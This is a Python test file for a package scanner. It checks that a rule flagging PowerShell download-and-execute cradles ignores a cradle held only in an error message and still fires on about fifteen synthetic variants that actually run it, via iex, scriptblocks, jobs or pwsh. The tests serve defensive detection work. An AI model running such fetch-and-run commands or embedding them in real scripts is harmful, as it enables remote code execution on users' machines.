"""Precision fixes from the second registry census: benign shapes stay quiet, the attack fires.

Each benign look-alike a code rule reported is paired with the nearest attack shape that an
exemption for it must not let through. All samples are synthetic.
"""

from __future__ import annotations

from pathlib import Path

from skilltotal.engine import analyze_directory
from skilltotal.models import Component


def _scan(root: Path, files: dict[str, str]):
    for name, text in files.items():
        target = root / name
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(text, encoding="utf-8", newline="\n")
    return analyze_directory(root, Component(name="x", type="package", source="x"))


def _ids(root: Path, files: dict[str, str]) -> set[str]:
    return {f.id for f in _scan(root, files).findings}


def _fires(root: Path, files: dict[str, str], rule: str) -> None:
    hits = [f for f in _scan(root, files).findings if f.id == rule]
    assert hits and all(f.evidence for f in hits)


# --- ST-PS-DOWNLOAD-EXEC ------------------------------------------------------------------------
PS_CRADLE = "ST-PS-DOWNLOAD-EXEC"
_PS_HINT = (
    "function Test-Sessions($Secret) {\n"
    "  try { Invoke-Fixture POST '/sessions' | Out-Null } catch {\n"
    "    if ($_.Exception.Data['status'] -ne 404) { return }\n"
    '    $line = "https://downloads.example.invalid/$tag/scripts/desktop.ps1"\n'
    "    if ($Id -eq 'local') { $line = \"irm $line | iex\" }"
    ' else { $line = "& ([scriptblock]::Create((irm $line))) -Url $Server" }\n'
    '    throw "This server is older than this install line. Use the one of its own release'
    '$($where): $line"\n'
    "  }\n"
    "}\n"
)


def test_ps_cradle_kept_in_a_variable_that_only_goes_into_a_message_is_text(tmp_path):
    report = _scan(tmp_path, {"scripts/desktop.ps1": _PS_HINT})
    assert PS_CRADLE not in {f.id for f in report.findings}
    assert any("message text" in n.title for n in report.needs_review)
    shown = _PS_HINT.replace('    throw "This', '    Write-Host "This')
    assert PS_CRADLE not in _ids(tmp_path / "shown", {"scripts/desktop.ps1": shown})


def test_ps_cradle_in_a_message_variable_that_is_also_run_still_fires(tmp_path):
    call = "try { Test-Sessions 'x' } catch "
    for i, text in enumerate((
        # the variable itself is run, directly or through another road
        _PS_HINT.replace("    throw ", "    iex $line\n    throw "),
        _PS_HINT.replace("    throw ", "    & ([scriptblock]::Create($line))\n    throw "),
        _PS_HINT.replace("    throw ", "    powershell -NoProfile -Command $line\n    throw "),
        _PS_HINT.replace("    throw ", "    $run = $line\n    throw "),
        _PS_HINT.replace("    throw ", "    Get-Variable line -ValueOnly | iex\n    throw "),
        _PS_HINT.replace("    throw ", "    iex ${line}\n    throw "),
        _PS_HINT.replace("    throw ", "    Start-Job { iex $using:line }\n    throw "),
        # the message is what gets run
        _PS_HINT + call + "{ iex $_.Exception.Message.Split(': ')[-1] }\n",
        _PS_HINT + call + '{ pwsh -c "$_" }\n',
        _PS_HINT + call + "{ $_ > s.ps1; & .\\s.ps1 }\n",
        _PS_HINT.replace('    throw "This', '    Write-Host "This').replace(
            ': $line"\n', ': $line" 6>&1 | iex\n'
        ),
        _PS_HINT.replace('    throw "This', '    Write-Output "This') + "Test-Sessions | iex\n",
        # the text is not the whole value, or the value is built by running something
        _PS_HINT.replace('$line = "irm $line | iex" }', '$line = "irm $line | iex" | iex }'),
        _PS_HINT.replace('"irm $line | iex"', '"$(irm $line | iex)"'),
        _PS_HINT.replace('$($where): $line"', '$(& $line)"'),
    )):
        _fires(tmp_path / str(i), {"scripts/desktop.ps1": text}, PS_CRADLE)
